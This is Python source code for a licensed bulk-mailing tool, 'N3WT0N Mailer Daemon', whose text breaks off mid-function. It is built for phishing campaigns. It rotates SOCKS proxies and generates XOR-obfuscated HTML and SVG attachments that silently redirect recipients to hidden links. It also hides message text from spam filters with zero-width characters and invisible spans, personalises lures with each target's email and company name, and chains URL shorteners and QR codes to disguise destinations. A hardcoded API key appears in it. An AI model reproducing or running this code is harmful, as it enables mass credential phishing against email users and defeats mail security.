#!/usr/bin/env python -W ignore::DeprecationWarning
import warnings
warnings.filterwarnings("ignore", category=DeprecationWarning) 
try:
    from html2image import Html2Image
    from PIL import Image
    import requests,urllib
    import urllib.request
    import zipfile
    import msal
    from datetime import timedelta, date,datetime
    import pyshorteners
    from sendgrid import SendGridAPIClient
    from sendgrid.helpers.mail import Mail, Attachment, FileContent, FileName, FileType, Disposition
    import sys
    import colorama,qrcode
    import pyzipper
    from colorama import Fore, Back, Style
    from email.mime.text import MIMEText
    from email.header import Header
    from email.mime.base import MIMEBase
    from email import encoders
    from base64 import encodebytes
    from os.path import basename
    from exchangelib import Credentials as EWSCredentials, Account, Configuration, Message, Mailbox, HTMLBody, DELEGATE, FileAttachment
    import smtplib
    import queue
    import platform
    import threading
    import concurrent.futures
    import certifi
    import os,hashlib,codecs,string,re,time,ssl,json,traceback,subprocess,shutil
    from email.mime.multipart import MIMEMultipart
    import random,string,base64
    from random import randrange, uniform
    from random import *
    import random
    from email.mime.image import MIMEImage
    from configparser import ConfigParser
    import configparser
    from email.utils import formataddr
    from dns import resolver
    from platform import system as system_name
    import uuid
    from urllib.parse import urlparse
    import urllib.parse
    from pathlib import Path
    import warnings
    warnings.filterwarnings("ignore", category=DeprecationWarning) 
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    import dns
    import pikepdf
    import socket
    import socks
    from tld import get_tld
    from urllib.request import urlopen
    import weasyprint
    from htmldocx import HtmlToDocx
    from io import BytesIO
    from bs4 import BeautifulSoup
    from docx import Document
    #from xhtml2pdf import pisa
    #import aspose.pdf as ap
except ImportError as e:
    print("Missing modules detected. Auto-installing from requirements.txt...")
    subprocess.check_call([sys.executable, "-m", "pip3", "install", "-r", "requirements.txt"])
    print("Restarting application...")
    os.execv(sys.executable, ['python'] + sys.argv)

PROXY_FILE = os.path.join("CONFIG", "proxy.txt")
LAST_USED_PROXY = None 

def _parse_proxy_line(line: str) -> dict | None:
    line = line.strip()
    if not line or line.startswith("#"):
        return None

    scheme = "socks5"
    if "://" in line:
        scheme, rest = line.split("://", 1)
        rest = rest.strip()
    scheme = scheme.lower()

    if "@" in rest:
        auth_part, host_part = rest.split("@", 1)

        auth_parts = auth_part.split(":")
        user = auth_parts[0] or None
        pwd = auth_parts[1] if len(auth_parts) > 1 else None

        host_port = host_part.split(":")
        if len(host_port) < 2:
            print(f"[!] Ignoring malformed proxy line: {line}")
            return None
        host = host_port[0]
        try:
            port = int(host_port[1])
        except ValueError:
            print(f"[!] Invalid port in proxy line: {line}")
            return None
    else:
        parts = rest.split(":")
        if len(parts) < 2:
            print(f"[!] Ignoring malformed proxy line: {line}")
            return None

        host = parts[0]
        try:
            port = int(parts[1])
        except ValueError:
            print(f"[!] Invalid port in proxy line: {line}")
            return None

        user = pwd = None
        if len(parts) >= 4:
            user = parts[2] or None
            pwd = parts[3] or None
        elif len(parts) == 3:
            user = parts[2] or None
    if scheme == "socks5":
        ptype = socks.SOCKS5
    elif scheme == "socks4":
        ptype = socks.SOCKS4
    elif scheme in ("http", "https"):
        ptype = socks.HTTP
    else:
        print(f"[!] Unknown proxy scheme '{scheme}' – line ignored")
        return None

    return {
        "type": ptype,
        "host": host,
        "port": port,
        "user": user,
        "pwd": pwd,
    }

def _check_proxies(proxies: list, timeout: int = 5, workers: int = 5) -> tuple[int, int]:
    total = len(proxies)

    if total == 0:
        print("[Proxy Checker] No proxies loaded – skipping check.")
        return 0, 0

    live = 0
    test_url = "https://ipv4.webshare.io"
    def _single_check(p):
        scheme = {socks.SOCKS5: "socks5", socks.SOCKS4: "socks4", socks.HTTP: "http"}[p["type"]]

        auth = ""
        if p["user"] and p["pwd"]:
            auth = f"{p['user']}:{p['pwd']}@"
        elif p["user"]:
            auth = f"{p['user']}@"

        proxy_url = f"{scheme}://{auth}{p['host']}:{p['port']}"
        proxies_dict = {"http": proxy_url, "https": proxy_url}
        try:
            resp = requests.get(test_url, proxies=proxies_dict, timeout=timeout, verify=False)
            return resp.ok
        except Exception:
            return False

    max_workers = min(workers, total)
    with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as executor:
        future_to_proxy = {executor.submit(_single_check, p): p for p in proxies}
        for future in concurrent.futures.as_completed(future_to_proxy):
            proxy = future_to_proxy[future]
            if future.result():
                live += 1
                _LIVE_PROXY_LIST.append(proxy)

    print(f"[Proxy Checker] Loaded {total} proxies – {live} are live (checked with {workers} workers).")
    return total, live

def load_proxies() -> list:
    proxies = []
    if not os.path.isfile(PROXY_FILE):
        return proxies

    with open(PROXY_FILE, "r", encoding="utf‑8") as f:
        for raw in f:
            proxy = _parse_proxy_line(raw)
            if proxy:
                proxies.append(proxy)
    return proxies

_LIVE_PROXY_LIST: list[dict] = []

if _LIVE_PROXY_LIST:
    with open(PROXY_FILE, "w", encoding="utf-8") as f:
        for p in _LIVE_PROXY_LIST:
            scheme = {socks.SOCKS5: "socks5", socks.SOCKS4: "socks4", socks.HTTP: "http"}[p["type"]]
            auth = ""
            if p["user"] and p["pwd"]:
                auth = f":{p['user']}:{p['pwd']}"
            elif p["user"]:
                auth = f":{p['user']}"
            line = f"{scheme}://{p['host']}:{p['port']}{auth}"
            f.write(line + "\n")

def _wrap_smtplib_with_proxy(proxy: dict):
    original_smtplib = smtplib
    socks.set_default_proxy(
        proxy_type=proxy["type"],
        addr=proxy["host"],
        port=proxy["port"],
        username=proxy["user"],
        password=proxy["pwd"],
        rdns=True,
    )
    socks.wrapmodule(smtplib)
    return original_smtplib

def _restore_smtplib(original_module):
    import importlib
    importlib.reload(smtplib)
    socks.set_default_proxy()

_proxy_idx  = 0
_proxy_lock = threading.Lock()

def next_proxy() -> dict | None:
    global _PROXY_LIST, _proxy_idx
    if not _PROXY_LIST:
        return None
    with _proxy_lock:
        proxy = _PROXY_LIST[_proxy_idx]
        _proxy_idx = (_proxy_idx + 1) % len(_PROXY_LIST)
    return proxy

if system_name().lower()=="windows":
  colorama.init(autoreset=True)
  def prRed(): return Fore.RED
  def prGreen(): return Fore.GREEN
  def prYellow(): return Fore.YELLOW
  def prBlack(): return Fore.BLACK

  def BRed(): return Back.RED
  def BGreen(): return Back.GREEN
  def BYellow(): return Back.YELLOW
  def BBlack(): return Fore.BLACK


  def prPurple(prt): print(prt)
  def prCyan(prt): print(prt)
  def prLightGray(prt): print(prt)
  def prBlack(prt): print(prt) 
else:
  def prRed(prt): return("\033[91m{}\033[00m" .format(prt))
  def prGreen(prt): return("\033[92m{}\033[00m" .format(prt))
  def prYellow(prt): return("\033[93m{}\033[00m" .format(prt))
  def prLightPurple(prt): return("\033[94m{}\033[00m" .format(prt))
  def prPurple(prt): return("\033[95m{}\033[00m" .format(prt))
  def prCyan(prt): return("\033[96m{}\033[00m" .format(prt))
  def prLightGray(prt): return("\033[97m{}\033[00m" .format(prt))
  def prBlack(prt): return("\033[98m{}\033[00m" .format(prt))

if system_name().lower()=="windows":
    os.system("title"+" N3WT0N MA1L3R DEAMON V.3.0 [ @MAXIN3WT0N ]")

def bin2hex(binn):
    import string
    sonuc = binn.encode('hex')
    return sonuc

def hex2bin(h):
  return codecs.decode(h,"hex")

def show_banner(expiry_date: str) -> None:
    os.system('cls' if os.name == 'nt' else 'clear')
    c1 = Fore.CYAN
    c2 = Fore.YELLOW
    c3 = Fore.GREEN
    w  = Style.RESET_ALL

    logo = f"""
{c2}        [ N3WT0N MAILER DEAMON V.3.0 - PROFESSIONAL WIZARD ]{w}
{c3}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{w}
{c1} 👤 {c3}Status:{c2} License Active
{c1} 📅 {c3}Expires:{c2} {expiry_date}
{c1} ⚙️  {c3}Mode:{c2} Ready to Launch
{c3}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{w}
    """
    print(logo)

def validate() -> tuple[bool, str | None, str | None]:
    key_file = "license.key"
    current_hwid = str(get_hardware_uuid())
    
    if os.path.isfile(key_file):
        with open(key_file, "r") as f:
            try:
                encoded_data = f.read().strip()
                decoded_bytes = base64.b64decode(encoded_data)
                content = decoded_bytes.decode('utf-8')
                data_part, saved_hash = content.rsplit("|", 1)
                check_hash = hashlib.md5(data_part.encode()).hexdigest()

                if saved_hash != check_hash:
                    print(f"{Fore.RED}[!] Security Alert: License file tampering detected!{Style.RESET_ALL}")
                    os.remove(key_file)
                    sys.exit(1)

                saved_key, saved_expiry = data_part.split("|")
                expiry_date = datetime.strptime(saved_expiry, "%Y-%m-%d").date()

                if expiry_date >= date.today():
                    print(f"{Fore.GREEN}[+] License Verified: {saved_key}{Style.RESET_ALL}")
                    print(f"{Fore.GREEN}[+] Access Granted Until: {saved_expiry}{Style.RESET_ALL}")
                else:
                    print(f"{Fore.YELLOW}[!] License expired on {saved_expiry}{Style.RESET_ALL}")
                    os.remove(key_file)
                    sys.exit(1)

            except Exception:
                print(f"{Fore.RED}[!] Invalid license file structure.{Style.RESET_ALL}")
                if os.path.exists(key_file):
                    os.remove(key_file)
                sys.exit(1)
    else:
        user_key = input(f"{Fore.CYAN}Enter License Key: {Style.RESET_ALL}").strip()
        try:
            api_url = f"https://newtonpmta.com.ng/license.php?key={user_key}&hwid={current_hwid}"
            response = requests.get(api_url, timeout=15).text.strip()

            if response.startswith("VALID|"):
                _, expiry = response.split("|")
                raw_payload = f"{user_key}|{expiry}"
                signature = hashlib.md5(raw_payload.encode()).hexdigest()
                final_string = f"{raw_payload}|{signature}"
                obfuscated_data = base64.b64encode(final_string.encode()).decode()

                with open(key_file, "w") as f:
                    f.write(obfuscated_data)

                print(f"{Fore.GREEN}[+] Activation Successful! Expires: {expiry}{Style.RESET_ALL}")
                saved_key, saved_expiry = user_key, expiry
            elif response == "LOCKED_TO_OTHER":
                print(f"{Fore.RED}[!] Error: Key locked to another HWID. Contact @MAX1N3WT0N{Style.RESET_ALL}")
                sys.exit(1)
            elif response == "suspended":
                print(f"{Fore.RED}[!] Error: This license is suspended.{Style.RESET_ALL}")
                sys.exit(1)
            elif response == "EXPIRED":
                print(f"{Fore.RED}[!] Error: This key has expired.{Style.RESET_ALL}")
                sys.exit(1)
            else:
                print(f"{Fore.RED}[!] Error: Invalid License Key.{Style.RESET_ALL}")
                sys.exit(1)
        except Exception:
            print(f"{Fore.RED}[!] Connection Error: Could not reach server.{Style.RESET_ALL}")
            sys.exit(1)

    show_banner(str(saved_expiry))

    def _print_menu() -> None:
        c1 = Fore.CYAN
        c2 = Fore.YELLOW
        c3 = Fore.GREEN
        w  = Style.RESET_ALL
        menu = f"""
{c2}=================== {c3}MAIN MENU{c2} ==================={w}
{c1} 1){c3} Start Campaign
{c1} 2){c3} Exit
{c2}===================================================={w}
"""
        print(menu)

    _print_menu()
    while True:
        choice = input(f"{Fore.CYAN}Select an option (1-2): {Style.RESET_ALL}").strip()
        if choice not in ("1", "2"):
            print(f"{Fore.RED}[!] Invalid option – please type 1 or 2.{Style.RESET_ALL}")
            continue
        break

    if choice == "2":
        print("\n")
        print(f"{Fore.GREEN}  ★★★★★  Thank you for using Newton Mailer Daemon!  ★★★★★{Style.RESET_ALL}")
        print(f"{Fore.CYAN}  Have a wonderful day – stay safe & keep hacking ethically!{Style.RESET_ALL}")
        print("\n")
        sys.exit(0)

    return True, saved_key, saved_expiry
    
def get_hardware_uuid():
    try:
        system = platform.system().lower()

        if system == "darwin":
            import objc
            from Foundation import NSBundle, NSString

            IOKit_bundle = NSBundle.bundleWithIdentifier_('com.apple.framework.IOKit')
            functions = [
                ("IOServiceGetMatchingService", b"II@"),
                ("IOServiceMatching", b"@*"),
                ("IORegistryEntryCreateCFProperty", b"@I@@I"),
            ]
            objc.loadBundleFunctions(IOKit_bundle, globals(), functions)

            def io_key(keyname):
                return IORegistryEntryCreateCFProperty(
                    IOServiceGetMatchingService(0, IOServiceMatching("IOPlatformExpertDevice".encode("utf-8"))),
                    NSString.stringWithString_(keyname), None, 0
                )

            uuid_obj = io_key("IOPlatformUUID")
            return str(uuid_obj) if uuid_obj else "UNKNOWN-MAC"

        elif system == "windows":
            return str(uuid.UUID(int=uuid.getnode()))

        elif system == "linux":
            uuid_path = "/sys/class/dmi/id/product_uuid"
            if os.path.exists(uuid_path):
                with open(uuid_path, "r") as f:
                    return f.read().strip()

            try:
                output = subprocess.check_output(["dmidecode", "-s", "system-uuid"], stderr=subprocess.DEVNULL)
                hwid = output.decode().strip()
                if hwid and hwid.lower() != "none":
                    return hwid
            except Exception:
                pass

            return str(uuid.UUID(int=uuid.getnode()))

        else:
            return str(uuid.getnode())

    except Exception as e:
        print(f"[!] HWID Error: {e}")
        return "UNKNOWN"
        
def GetNainIP():
    from requests import get
    ip = get('https://api.ipify.org').text
    return str(ip)

def get_windows_uuid():
    try:
        ip = str(uuid.uuid1())
        ip = "".join(ip.split('-', 2)[-1])
        n_ip,ip = ip.split('-', 1)
        ip = ip.split('-', 1)[-1]
        ip = ip+n_ip
        return ip
    except:
        pass 

    return str(GetNainIP())

import dns.resolver

def log_mx_for_email(email: str):
    domain = email.split('@')[-1]
    try:
        answers = dns.resolver.resolve(domain, 'MX')
        print(f"[MX] {email} →")
        for rdata in answers:
            print(f"   {rdata.exchange} (priority {rdata.preference})")
    except Exception as e:
        print(f"[MX] {email} → lookup failed: {e}")

def DemonHtml(filename):
    contentdata = codecs.open(filename,'r','utf8').read()
    attdata = auto_code_html(contentdata)
    if os.path.isfile(filename):
        os.remove(filename)
    f = open(filename, "w+")
    f.write(attdata)
    f.close()
    return filename

def MakeHtml(email,filename,attch):
    try:
        contentdata = codecs.open(attch,'r','utf8').read()
        attdata = findString(email,contentdata)['text']
        filename = findString(email,filename)['text']
        directory = "ATT"
        if not os.path.exists(directory):
            os.makedirs(directory)
        tempfile  = "ATT/"+filename
        if os.path.isfile(tempfile):
            os.remove(tempfile)
        f = open(tempfile, "w+")
        f.write(attdata)
        f.close()
        return tempfile
    except Exception as e:
        print(str(e))

def MakeHtmlLink(email,filename,contentdata):
    try:
        #contentdata = codecs.open(attch,'r','utf8').read()
        attdata = findString(email,contentdata)['text']
        filename = findString(email,filename)['text']
        directory = "ATT"
        if not os.path.exists(directory):
            os.makedirs(directory)
        tempfile  = "ATT/"+filename
        if os.path.isfile(tempfile):
            os.remove(tempfile)
        f = open(tempfile, "w+")
        f.write(attdata)
        f.close()
        return tempfile
    except Exception as e:
        print(str(e))

def string_to_hex(string):
    hex_string = ''
    for char in string:
        hex_string += '%' + char.encode('utf-8').hex()
    return hex_string

def auto_code(link):
    xor_key = random.randint(5, 200)
    encrypted = xor_encrypt(link, xor_key)
    enc_str = ','.join(map(str, encrypted))
    
    fn_decrypt = ''.join(random.choices(string.ascii_lowercase, k=8))
    arr_var = ''.join(random.choices(string.ascii_lowercase, k=6))
    key_var = ''.join(random.choices(string.ascii_lowercase, k=5))
    trigger_fn = ''.join(random.choices(string.ascii_lowercase, k=7))
    img_id = ''.join(random.choices(string.ascii_lowercase, k=6))
    
    fake_data = ''.join(
        f"<span style='display:none'>{''.join(random.choices(string.ascii_letters + string.digits, k=64))}</span>\n"
        for _ in range(500)
    )

    css_noise = ''.join(random.choices(string.ascii_letters + string.digits, k=15000))

    html = f"""
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<style>body {{ margin:0;padding:0;background:#fdfdfd; }} /* {css_noise} */</style>
<title>Loading...</title>
</head>
<body>
{fake_data}
<img src="track.gif" id="{img_id}" style="display:none">

<script>
function {fn_decrypt}(a,k) {{
    var r = "";
    for (var i=0;i<a.length;i++) {{
        r += String.fromCharCode(a[i]^k);
    }}
    return r;
}}

(function {trigger_fn}() {{
    var {key_var} = {xor_key};
    var {arr_var} = [{enc_str}];
    var img = document.getElementById('{img_id}');
    img.onload = function() {{
        setTimeout(function(){{
            window.location.replace({fn_decrypt}({arr_var}, {key_var}));
        }}, 1500);
    }};
    img.src = "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw==";
}})();
</script>
</body>
</html>
""".strip()
    return html

def xor_encrypt(text, data, key):
    return [ord(c) ^ key for c in data]

def auto_code_svg(link):
    xor_key1 = random.randint(10, 150)
    xor_key2 = random.randint(151, 255)

    first_pass = xor_encrypt(link, xor_key1)
    second_pass = xor_encrypt(''.join([chr(c) for c in first_pass]), xor_key2)
    enc_str = ','.join(str(b) for b in second_pass)

    rand = lambda n: ''.join(random.choices(string.ascii_lowercase, k=n))

    fn_dec1 = rand(8)
    fn_dec2 = rand(8)
    var_key1 = rand(5)
    var_key2 = rand(5)
    var_arr = rand(6)
    temp_var = rand(6)
    trigger_fn = rand(7)
    junk_fn = rand(6)
    junk_call = rand(6)

    svg = f'''<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg" width="100%" height="100%">
<script type="text/javascript"><![CDATA[
function {fn_dec1}(a,k){{
    var {temp_var} = [];
    for(var i=0;i<a.length;i++) {{
        {temp_var}.push(a[i]^k);
    }}
    return {temp_var};
}}

function {fn_dec2}(b,k){{
    var r="",i=0;
    while(i<b.length){{
        r+=String.fromCharCode(b[i++]^k);
    }}
    return r;
}}

(function {trigger_fn}(){{
    var {var_key1} = {xor_key2};
    var {var_key2} = {xor_key1};
    var {var_arr} = [{enc_str}];
    var first = {fn_dec1}({var_arr},{var_key1});
    var final = {fn_dec2}(first,{var_key2});
    setTimeout(function(){{
        location["replace"](final);
    }}, 1500);
}})();

function {junk_fn}() {{
    var x = "{rand(5)}"; return x.split('').reverse().join('');
}} {junk_call}();
]]></script>
</svg>'''.strip()

    return svg

    
def auto_code_html(text):
    inner_script_content = f"document.write(decodeURIComponent(escape({text})))"
    char_codes = ','.join(str(ord(c)) for c in inner_script_content)
    obfuscated = f"eval(String.fromCharCode({char_codes}))"
    message = f"<html>\r\n<head>\r\n<script>{obfuscated}</script>\r\n</head>\r\n<body>\r\n<p>\r\n<div></div>\r\n</p>\r\n</body>\r\n</html>"
    return message
    
def obfuscate_html(html, level):
    """
    Applies various levels of obfuscation to the HTML content.
    """
    if level == 0:
        return html

    # Level 1: Insert zero-width non-joiner characters
    if level >= 1:
        words = html.split(' ')
        for i in range(len(words) // 5): # Insert into every 5th word
            index = random.randint(0, len(words) - 1)
            word = words[index]
            if '<' not in word and '>' not in word: # Avoid breaking HTML tags
                char_index = random.randint(1, len(word) - 1) if len(word) > 1 else 0
                words[index] = word[:char_index] + '&zwnj;' + word[char_index:]
        html = ' '.join(words)

    # Level 2: Add random HTML comments
    if level >= 2:
        for _ in range(random.randint(5, 15)):
            comment = f""
            # Insert comment into a random position in the body
            if '</body>' in html:
                html = html.replace('</body>', f'{comment}</body>', 1)
            else:
                html += comment

    # Level 3: Use hidden span tags
    if level >= 3:
        for _ in range(random.randint(5, 10)):
            hidden_text = f'<span style="display:none;font-size:0px;color:#ffffff;line-height:0px;">{Random(random.randint(15, 40))}</span>'
            if '</body>' in html:
                html = html.replace('</body>', f'{hidden_text}</body>', 1)
            else:
                html += hidden_text

    # Level 4: Replace characters with HTML entities
    if level >= 4:
        # Only replace a small percentage to avoid making the source unreadable
        char_list = list(html)
        for i in range(len(char_list) // 20): # Obfuscate 5% of characters
            idx = random.randint(0, len(char_list) - 1)
            if char_list[idx].isalpha():
                char_list[idx] = f"&#{ord(char_list[idx])};"
        html = "".join(char_list)

    return html

custom_smtp = {
    "smtpserv": "digievo-co.mail.protection.outlook.com",
    "port": 25,
    "username": "",
    "password": "",
    "secure": False,
    "authy": False
}

def zip_file(source_file, zip_name, password=None):
    try:
        with pyzipper.AESZipFile(zip_name, 'w', compression=pyzipper.ZIP_DEFLATED, encryption=pyzipper.WZ_AES) as zipf:
            if password:
                zipf.setpassword(password.encode())
            zipf.write(source_file, os.path.basename(source_file))
        return zip_name
    except Exception as e:
        print(f"[!] Error zipping file: {e}")
        return None

def RandomLineFromFile(path):
    try:
        with open(path, 'r', encoding='utf-8') as f:
            lines = [line.strip() for line in f if line.strip()]
        return random.choice(lines) if lines else ''
    except:
        return ''

def findString(email,xstring):

    imagesattached = []

    try:
        username = email.split('@')[0]
        
        mename = username.capitalize()
        domain = email.split('@')[1]
        domain_name = domain.split('.')[0].capitalize()
        domain_type = domain.split('.')[1]
        companyname = ''
        if mename[0:3] :
            mename3 = mename[0:3]
        else:
            mename3 = mename

        
        try:
            response = urlopen(f"https://duckduckgo.com/ac/?q={domain}&type=list")
            string = response.read().decode('utf-8')
            json_obj = json.loads(string)
            companyname = json_obj[0]['name']
        except Exception as e:
            errr = e
        else:
            pass


        if not companyname:
            companyname = domain_name
        
        xstring = xstring.replace("{email}", email)
        xstring = xstring.replace("{year}", time.strftime("%Y"))
        xstring = xstring.replace("[year]", time.strftime("%Y"))
        xstring = xstring.replace("{equal}", "=")
        xstring = xstring.replace("{randomhash}", RandomHash(32))
        xstring = xstring.replace("{upperrandom}", RandomUpper(25))
        xstring = xstring.replace("{lowerrandom}", RandomLower(25))
        xstring = xstring.replace("{random}", Random())
        xstring = xstring.replace("[random]", Random(10))
        xstring = xstring.replace("{number}",RandomNumber())
        xstring = xstring.replace("[number]", RandomNumber(10))
        xstring = xstring.replace("{mename}", mename)
        xstring = xstring.replace("{mename3}", mename3.upper())
        xstring = xstring.replace("{frmsite}", domain_name)
        xstring = xstring.replace("{domain}", domain)
        xstring = xstring.replace("{companyname}", companyname)
        xstring = xstring.replace("{base64email}", base64encode(email))
        xstring = xstring.replace("{hexemail}", str2hex(email))
        xstring = xstring.replace("{time}", time.strftime("%H:%M:%S %p"))
        xstring = xstring.replace("{sec}", time.strftime("%S"))
        xstring = xstring.replace("{secs}", Random(8))
        xstring = xstring.replace("{date}", time.strftime("%d %B, %Y"))
        xstring = xstring.replace("{dayoftheweek}", time.strftime("%A"))
        xstring = xstring.replace("{monthoftheyear}", time.strftime("%B"))
        xstring = xstring.replace("[Time_own_format]", time.strftime("%d %B, %Y") + time.strftime("%H:%M:%S %p"))
        xstring = xstring.replace("{randomfname}", RandomLineFromFile("config/fnames.txt"))
        xstring = xstring.replace("{randomlname}", RandomLineFromFile("config/lnames.txt"))
        xstring = xstring.replace("{randomcompany}", RandomLineFromFile("config/companynames.txt"))


        numregex = '{number(.*)}'
        pattern = r'{number(?:.|\n)*?}'

        textregex = '{random(.*)}'
        textpattern = r'{random(?:.|\n)*?}'

        cmdbaseregex = 'base64{(.*?)}'
        cmdbasepattern = r'base64{(?:.*?)}'

        #link_band = 'linkbind{(.*?)}'
        #link_band_pattern = 'linkbind{(?:.*?)}'

        dateeregex = '{date(.*?)}'
        datepattern = r'{date(?:.|\n)*?}'

        numresult = re.findall(pattern, xstring, flags=re.DOTALL)

        textresult = re.findall(textpattern, xstring, flags=re.DOTALL)

        cmdbaseresult = re.findall(cmdbasepattern, xstring, flags=re.DOTALL)

        link_band = 'linkbind{(.*?)}'
        link_band_pattern = 'linkbind{(?:.*?)}'
        link_bandresult = re.findall(link_band_pattern, xstring, flags=re.DOTALL)

        Qrscan_band = 'Qrcodescan{(.*?)}'
        Qrscan_pattern = 'Qrcodescan{(?:.*?)}'
        Qrscan_result = re.findall(Qrscan_pattern, xstring, flags=re.DOTALL)        

        for found in numresult:
            #print(found)
            nr = re.search(numregex, found).group(1)
            xstring = xstring.replace(str(found), RandomNumber(nr))

        for tfound in textresult:
            tr = re.search(textregex, tfound).group(1)
            xstring = xstring.replace(str(tfound), Random(tr))

        for datefound in re.findall(datepattern, xstring, flags=re.DOTALL):
            dr = re.search(dateeregex, datefound).group(1)
            #date_1 = datetime.datetime.strptime(start_date, "%d %B, %Y")
            xstring = xstring.replace(str(datefound), (datetime.now() + timedelta(days=int(dr)) ).strftime('%d %B, %Y'))

        urlencoderegex = 'urlencode(\\(.*?)\\)'
        urlencodepattern = 'urlencode\\((?:.*?)\\)'
        urlencodresult = re.findall(urlencodepattern, xstring, flags=re.DOTALL)

        for urlencodfound in urlencodresult:
                #print(str(cmdbfound))
                cr = re.search('\\((.*?)\\)', urlencodfound).group(1)
                #print(cr)
                xstring = xstring.replace(str(urlencodfound),urllib.parse.quote_plus(cr.encode('utf-8')))
                #print(xstring)

        for cmdbfound in cmdbaseresult:
            #print(str(cmdbfound))
            cr = re.search('{(.*?)}', cmdbfound).group(1)
            #print(cr)
            xstring = xstring.replace(str(cmdbfound), base64encode(str(cr)))

        for linkfound in link_bandresult:
            lr = re.search('{(.*?)}', linkfound).group(1)
            URL_target,URL_link_taget = lr.split(",")
            poison_url_code = MakeRequest(URL_target, URL_link_taget);
            date = datetime.now().strftime("%Y%m%d%H%M%S");
            reply_text = poison_url_code;
            xstring = xstring.replace(str(linkfound), reply_text)
        
        for Qrscan_found in Qrscan_result:
            lr = re.search('{(.*?)}', Qrscan_found).group(1)
            data = lr
            qr = qrcode.QRCode(version=1, error_correction=qrcode.constants.ERROR_CORRECT_L, box_size=QR_PARAMS['box_size'], border=QR_PARAMS['border'])
            qr.add_data(data)
            qr.make(fit=True)
            img = qr.make_image(fill_color=QR_PARAMS['color'], back_color=QR_PARAMS['bgcolor'])
            imagename = Random(6)+'.'+QR_PARAMS['imagetype']
            saveimagename = 'MAX_PICS/'+imagename
            os.makedirs("MAX_PICS", exist_ok=True)
            img.save(saveimagename)
            toDelete.append(saveimagename)
            imagesattached.append(os.path.abspath(saveimagename))
            xstring = xstring.replace(str(Qrscan_found), os.path.abspath(saveimagename))
    except:
        return {'text':xstring, 'images':''}    

    return {'text':str(xstring), 'images':imagesattached}

def convert_to_webp(source,type):
    """Convert image to webp.

    Args:
        source (pathlib.Path): Path to source image

    Returns:
        pathlib.Path: path to new image
    """
    image = Image.open(source)
    destination = source.replace("png", type)
        

    #image = Image.open(source)  # Open image
    image.save(destination)  # Convert image to webp

    return destination

def itsurl(link):
    regex = re.compile(
        r'^(?:http|ftp)s?://' # http:// or https://
        r'(?:(?:[A-Z0-9](?:[A-Z0-9-]{0,61}[A-Z0-9])?\.)+(?:[A-Z]{2,6}\.?|[A-Z0-9-]{2,}\.?)|' #domain...
        r'localhost|' #localhost...
        r'\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})' # ...or ip
        r'(?::\d+)?' # optional port
        r'(?:/?|[/?]\S+)$', re.IGNORECASE)
    return re.match(regex, link) is not None # True
    
def TinyUrl(link):
    try:
        for _ in range(5):
            try:
                r = requests.get(f"https://tinyurl.com/api-create.php?url={urllib.parse.quote(link)}", timeout=10)
                if r.status_code == 200 and r.text:
                    return r.text.strip()
            except:
                time.sleep(2)
        return link
    except:
        return link

def IsGdUrl(link):
    try:
        for _ in range(5):
            try:
                r = requests.get(f"https://is.gd/create.php?format=simple&url={urllib.parse.quote(link)}", timeout=10)
                if r.status_code == 200 and r.text:
                    return r.text.strip()
            except:
                time.sleep(2)
        return link
    except:
        return link

def DaGdUrl(link):
    try:
        for _ in range(5):
            try:
                r = requests.get(f"https://da.gd/s?url={urllib.parse.quote(link)}", timeout=10)
                if r.status_code == 200 and r.text:
                    return r.text.strip()
            except:
                time.sleep(2)
        return link
    except:
        return link

def Cuttly(link):
    api_key = 'a5d8449831136c049310a5041c3b3e34'
    try:
        for _ in range(5):
            try:
                r = requests.get('https://cutt.ly/api/api.php',
                                 params={'key': api_key, 'short': link},
                                 timeout=10)
                if r.status_code == 200:
                    data = r.json()
                    if data.get('url', {}).get('status') == 7:
                        return data['url']['shortLink']
            except:
                time.sleep(2)
        return link
    except:
        return link

def OsdblinkUrl(link):
    try:
        for _ in range(5):
            try:
                r = requests.get('https://osdb.link/api', params={'url': link}, timeout=10)
                if r.status_code == 200 and r.text:
                    return r.text.strip()
            except:
                time.sleep(2)
        return link
    except:
        return link

def ClckruUrl(link):
    try:
        for _ in range(5):
            try:
                r = requests.get('https://clck.ru/--', params={'url': link}, timeout=10)
                if r.status_code == 200 and r.text:
                    return r.text.strip()
            except:
                time.sleep(2)
        return link
    except:
        return link

def MakeRequest(url, target_url):
    try:
        payload = {"dm_store_url":target_url}
        headers = {'Content-Type': 'application/x-www-form-urlencoded'}
        response = requests.post(url, data=payload, headers=headers)

        pastebin_url = response.text
        return pastebin_url
    except:
        return "Oops!", sys.exc_info()[0], "occurred."

def Random(number=15):
    min_char = int(number)
    max_char = int(number)
    allchar = string.ascii_letters + string.digits
    rara = "".join(choice(allchar) for x in range(randint(min_char, max_char)))
    return rara

def RandomNumber(number=15):
    min_char = int(number)
    max_char = int(number)
    allchar = string.digits
    rara = "".join(choice(allchar) for x in range(randint(min_char, max_char)))
    return rara

def RandomUpper(length=25):
    chars = string.ascii_uppercase + string.digits
    return ''.join(choice(chars) for _ in range(length))

def RandomLower(length=25):
    chars = string.ascii_lowercase + string.digits
    return ''.join(choice(chars) for _ in range(length))

def RandomHash(length=32):
    raw = os.urandom(64)
    return hashlib.md5(raw).hexdigest()[:length]
    
def base64encode(data):
    data = data.strip()

    if val_url(data):
        encoded = base64.urlsafe_b64encode(data.encode("utf-8")).decode("utf-8")
    else:
        encoded = base64.b64encode(data.encode("utf-8")).decode("utf-8")

    return encoded.rstrip("=")

def base64encodeURL(data):
    encodedBytes = base64.urlsafe_b64encode(data.encode("utf-8"))
    encodedBytes = str(encodedBytes, "utf-8")
    return encodedBytes

def baseNewe(message):
    import base64
    message_bytes = message.encode('ascii')
    base64_bytes = base64.b64encode(message_bytes)
    base64_message = base64_bytes.decode('ascii')
    return base64_message

def val_url(url):
    regex = re.compile(
            r'^((http?|ftp)://|(www|ftp)\.)[a-z0-9-]+(\.[a-z0-9-]+)+([/?].*)?$', re.IGNORECASE)
    #p = re.compile('^(([^:/?#]+):)?(//([^/?#]*))?([^?#]*)(\?([^#]*))?(#(.*))?')
    #m = p.match(url)
    result = re.match(regex, url)
    if result:
